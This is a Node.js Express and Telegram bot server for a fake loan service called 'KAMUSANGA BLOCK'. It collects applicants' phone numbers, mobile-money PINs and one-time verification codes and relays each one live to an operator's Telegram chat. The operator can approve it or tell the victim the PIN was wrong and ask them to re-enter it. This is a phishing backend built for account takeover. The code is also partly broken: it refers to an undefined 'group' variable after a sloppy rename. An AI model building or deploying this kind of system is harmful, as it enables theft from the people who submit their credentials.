
const express = require("express");
const rateLimit = require("express-rate-limit");
const TelegramBot = require("node-telegram-bot-api");
const { Pool } = require("pg");
const crypto = require("crypto");
require("dotenv").config();

const app = express();
app.use(express.json());

const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const ADMIN_CHAT_ID = process.env.TELEGRAM_ADMIN_CHAT_ID;
const DATABASE_URL = process.env.DATABASE_URL;

if (!BOT_TOKEN || !ADMIN_CHAT_ID || !DATABASE_URL) {
  throw new Error("Missing required environment variables.");
}

const pool = new Pool({
  connectionString: DATABASE_URL,
  ssl: DATABASE_URL.includes("localhost")
    ? false
    : { rejectUnauthorized: false }
});

const bot = new TelegramBot(BOT_TOKEN, { polling: true });

app.use("/api/", rateLimit({
  windowMs: 15 * 60 * 1000,
  max: 60
}));

function newId() {
  return crypto.randomUUID();
}

function clean(value, max = 120) {
  return String(value ?? "").trim().slice(0, max);
}

// Create verification request
async function createRequest(stage, applicationId, details) {
  const id = newId();

  await pool.query(
    `INSERT INTO verification_requests
    (id, application_id, stage, status, submitted_details)
    VALUES ($1, $2, $3, 'pending', $4::jsonb)`,
    [id, applicationId, stage, JSON.stringify(details)]
  );

  return id;
}

// Telegram buttons
function adminOptions(stage, id) {
  if (stage === "membership") {
    return [[
      { text: "✅ ALLOW", callback_data: `ma:${id}` },
      { text: "🔄 REJECT GROUP", callback_data: `mg:${id}` },
      { text: "❌ REJECT MEMBERSHIP", callback_data: `mr:${id}` }
    ]];
  }

  return [[
    { text: "✅ ALLOW", callback_data: `va:${id}` },
    { text: "❌ REJECT", callback_data: `vr:${id}` }
  ]];
}

// Send Telegram message
async function sendAdminMessage(message, stage, id) {
  return bot.sendMessage(ADMIN_CHAT_ID, message, {
    reply_markup: {
      inline_keyboard: adminOptions(stage, id)
    }
  });
}

// Website routes
app.get("/", (req, res) => {
  res.sendFile(__dirname + "/index.html");
});

app.get("/frontend-telegram.js", (req, res) => {
  res.sendFile(__dirname + "/frontend-telegram.js");
});

app.get("/health", (req, res) => {
  res.json({ ok: true });
});

// Check administrator decision
app.get("/api/status/:id", async (req, res) => {
  try {
    const result = await pool.query(
      `SELECT status, stage
       FROM verification_requests
       WHERE id = $1`,
      [req.params.id]
    );

    if (!result.rows.length) {
      return res.status(404).json({
        error: "Verification request not found."
      });
    }

    res.json({
      status: result.rows[0].status,
      stage: result.rows[0].stage
    });

  } catch (error) {
    console.error("Status error:", error);

    res.status(500).json({
      error: "Could not check verification status."
    });
  }
});

// FIRST VERIFICATION: PHONE AND GROUP
app.post("/api/verify-member", async (req, res) => {
  try {
    const body = req.body || {};

    const phone = clean(body.phone, 10);
    const pin= clean(body.group, 2);
    const applicationId = clean(body.applicationId, 80) || newId();
    const details = body.application || {};

    if (!/^0[89]\d{8}$/.test(phone)) {
      return res.status(400).json({
        error: "Enter a valid 10-digit phone number."
      });
    }

    if (!/^\d{1,2}$/.test(group)) {
      return res.status(400).json({
        error: "Enter a valid pinnumber."
      });
    }

    const applicant = {
      fullName: clean(details.fullName),
      email: clean(details.email),
      contactNumber: clean(details.contactNumber),
      loanAmount: Number(details.loanAmount || 0),
      repaymentMonths: Number(details.repaymentMonths || 0),
      operator: clean(details.operator),
      receivingPhone: phone,
      groupNumber: group
    };

    await pool.query(
      `INSERT INTO applications
      (id, full_name, email, contact_number, loan_amount,
       repayment_months, operator, receiving_phone,
       group_number, application_data)
      VALUES ($1,$2,$3,$4,$5,$6,$7,$8,$9,$10::jsonb)
      ON CONFLICT (id) DO UPDATE SET
       full_name = EXCLUDED.full_name,
       email = EXCLUDED.email,
       contact_number = EXCLUDED.contact_number,
       loan_amount = EXCLUDED.loan_amount,
       repayment_months = EXCLUDED.repayment_months,
       operator = EXCLUDED.operator,
       receiving_phone = EXCLUDED.receiving_phone,
       group_number = EXCLUDED.group_number,
       application_data = EXCLUDED.application_data,
       updated_at = NOW()`,
      [
        applicationId,
        applicant.fullName,
        applicant.email,
        applicant.contactNumber,
        Number.isFinite(applicant.loanAmount) ? applicant.loanAmount : 0,
        Number.isFinite(applicant.repaymentMonths) ? applicant.repaymentMonths : 0,
        applicant.operator,
        phone,
        group,
        JSON.stringify(details)
      ]
    );

    const requestId = await createRequest(
      "member",
      applicationId,
      applicant
    );

    await sendAdminMessage(
      `🔔 KAMUSANGA BLOCK — FIRST VERIFICATION\n\n` +
      `👤 Name: ${applicant.fullName}\n` +
      `📞 Contact: ${applicant.contactNumber}\n` +
      `💵 Loan: $${applicant.loanAmount}\n` +
      `📅 Period: ${applicant.repaymentMonths} months\n` +
      `📡 Operator: ${applicant.operator}\n` +
      `🔵 Phone submitted: ${phone}\n` +
      `👥 pinnumber: ${group}`,
      "member",
      requestId
    );

    res.json({
      success: true,
      requestId,
      applicationId,
      status: "pending"
    });

  } catch (error) {
    console.error("First verification error:", error);

    res.status(500).json({
      error: "Could not submit first verification."
    });
  }
});

// SECOND VERIFICATION: OTP Verification NUMBER
app.post("/api/verify-membership", async (req, res) => {
  try {
    const body = req.body || {};

    const applicationId = clean(body.applicationId, 80);
    const membershipNumber = clean(body.membershipNumber, 80);

    if (!applicationId || !membershipNumber) {
      return res.status(400).json({
        error: "Application ID and OTP Verification number are required."
      });
    }

    const previous = await pool.query(
      `SELECT id FROM verification_requests
       WHERE application_id = $1
       AND stage = 'member'
       AND status = 'approved'
       ORDER BY created_at DESC LIMIT 1`,
      [applicationId]
    );

    if (!previous.rows.length) {
      return res.status(403).json({
        error: "First verification has not been approved."
      });
    }

    const application = await pool.query(
      `SELECT id, full_name, loan_amount, receiving_phone, group_number
       FROM applications
       WHERE id = $1`,
      [applicationId]
    );

    if (!application.rows.length) {
      return res.status(404).json({
        error: "Application not found."
      });
    }

    const applicant = application.rows[0];

    await pool.query(
      `UPDATE applications
       SET membership_number = $2,
           updated_at = NOW()
       WHERE id = $1`,
      [applicationId, membershipNumber]
    );

    const requestId = await createRequest(
      "membership",
      applicationId,
      {
        membershipNumber,
        groupNumber: applicant.group_number
      }
    );

    await sendAdminMessage(
      `🔔 KAMUSANGA BLOCK — OTP Verification VERIFICATION\n\n` +
      `👤 Name: ${applicant.full_name || "Not provided"}\n` +
      `🟣 OTP Verification Number: ${membershipNumber}\n` +
      `👥 pinNumber: ${applicant.group_number || "Not provided"}\n` +
      `🔵 Phone: ${applicant.receiving_phone || "Not provided"}\n` +
      `💵 Loan: $${Number(applicant.loan_amount || 0)}`,
      "membership",
      requestId
    );

    res.json({
      success: true,
      requestId,
      applicationId,
      status: "pending"
    });

  } catch (error) {
    console.error("Second verification error:", error);

    res.status(500).json({
      error: "Could not submit OTP Verification verification."
    });
  }
});

// RETRY pinNUMBER AFTER REJECT GROUP
app.post("/api/retry-group", async (req, res) => {
  try {
    const body = req.body || {};

    const applicationId = clean(body.applicationId, 80);
    const pin= clean(body.group, 2);

    if (!applicationId || !group) {
      return res.status(400).json({
        error: "Application ID and pinnumber are required."
      });
    }

    if (!/^\d{1,2}$/.test(group)) {
      return res.status(400).json({
        error: "Enter a valid pinnumber."
      });
    }

    // Confirm that the latest OTP Verification request was rejected for its group.
    const previous = await pool.query(
      `SELECT id, submitted_details
       FROM verification_requests
       WHERE application_id = $1
       AND stage = 'membership'
       AND status = 'rejected_group'
       ORDER BY created_at DESC
       LIMIT 1`,
      [applicationId]
    );

    if (!previous.rows.length) {
      return res.status(403).json({
        error: "pincorrection is not currently available."
      });
    }

    const previousDetails = previous.rows[0].submitted_details || {};
    const membershipNumber = clean(
      previousDetails.membershipNumber ||
      (typeof previousDetails === "string"
        ? JSON.parse(previousDetails).membershipNumber
        : ""),
      80
    );

    if (!membershipNumber) {
      return res.status(400).json({
        error: "OTP Verification number could not be recovered."
      });
    }

    const application = await pool.query(
      `SELECT id, full_name, loan_amount, receiving_phone
       FROM applications
       WHERE id = $1`,
      [applicationId]
    );

    if (!application.rows.length) {
      return res.status(404).json({
        error: "Application not found."
      });
    }

    const applicant = application.rows[0];

    // Save the corrected pinnumber without deleting OTP Verification number.
    await pool.query(
      `UPDATE applications
       SET group_number = $2,
           updated_at = NOW()
       WHERE id = $1`,
      [applicationId, group]
    );

    // Create a fresh OTP Verification verification request.
    const requestId = await createRequest(
      "membership",
      applicationId,
      {
        membershipNumber,
        groupNumber: group
      }
    );

    await sendAdminMessage(
      `🔔 KAMUSANGA BLOCK — pinCORRECTION\n\n` +
      `👤 Name: ${applicant.full_name || "Not provided"}\n` +
      `🟣 OTP Verification Number: ${membershipNumber}\n` +
      `👥 Corrected pinNumber: ${group}\n` +
      `🔵 Phone: ${applicant.receiving_phone || "Not provided"}\n` +
      `💵 Loan: $${Number(applicant.loan_amount || 0)}`,
      "membership",
      requestId
    );

    res.json({
      success: true,
      requestId,
      applicationId,
      status: "pending"
    });

  } catch (error) {
    console.error("pinretry error:", error);

    res.status(500).json({
      error: "Could not submit corrected pinnumber."
    });
  }
});

// TELEGRAM ADMINISTRATOR DECISIONS
bot.on("callback_query", async (query) => {
  try {
    if (
      !query.message ||
      String(query.message.chat.id) !== String(ADMIN_CHAT_ID)
    ) {
      await bot.answerCallbackQuery(query.id, {
        text: "Not authorized."
      });
      return;
    }

    const [action, id] = String(query.data || "").split(":");

    const actions = {
      va: {
        stage: "member",
        decision: "approved"
      },
      vr: {
        stage: "member",
        decision: "rejected"
      },
      ma: {
        stage: "membership",
        decision: "approved"
      },
      mg: {
        stage: "membership",
        decision: "rejected_group"
      },
      mr: {
        stage: "membership",
        decision: "rejected_membership"
      }
    };

    const selected = actions[action];

    if (!selected || !id) {
      await bot.answerCallbackQuery(query.id, {
        text: "Unknown action."
      });
      return;
    }

    const result = await pool.query(
      `UPDATE verification_requests
       SET status = $2
       WHERE id = $1
       AND stage = $3
       AND status = 'pending'
       RETURNING application_id`,
      [id, selected.decision, selected.stage]
    );

    if (!result.rows.length) {
      await bot.answerCallbackQuery(query.id, {
        text: "Request already decided or stage mismatch."
      });
      return;
    }

    let message;

    if (action === "va") {
      message = "Member verification approved.";
    } else if (action === "vr") {
      message = "Member verification rejected.";
    } else if (action === "ma") {
      message = "OTP Verification approved.";
    } else if (action === "mg") {
      message = "pinnumber rejected. Member must correct it.";
    } else {
      message = "OTP Verification rejected. OTP Verification may have expired.";
    }

    await bot.answerCallbackQuery(query.id, {
      text: message
    });

    await bot.editMessageReplyMarkup(
      { inline_keyboard: [] },
      {
        chat_id: query.message.chat.id,
        message_id: query.message.message_id
      }
    );

  } catch (error) {
    console.error("Telegram callback error:", error);

    try {
      await bot.answerCallbackQuery(query.id, {
        text: "Could not save decision."
      });
    } catch {}
  }
});

// TELEGRAM START COMMAND
bot.onText(/\/start/, async (msg) => {
  if (String(msg.chat.id) === String(ADMIN_CHAT_ID)) {
    await bot.sendMessage(
      msg.chat.id,
      "KAMUSANGA BLOCK verification bot is connected successfully."
    );
  }
});

bot.on("polling_error", error => {
  console.error("Telegram polling error:", error.message);
});

// START SERVER
app.listen(PORT, "0.0.0.0", () => {
  console.log(`KAMUSANGA BLOCK running on port ${PORT}`);
});

process.on("SIGTERM", async () => {
  bot.stopPolling();
  await pool.end();
  process.exit(0);
});
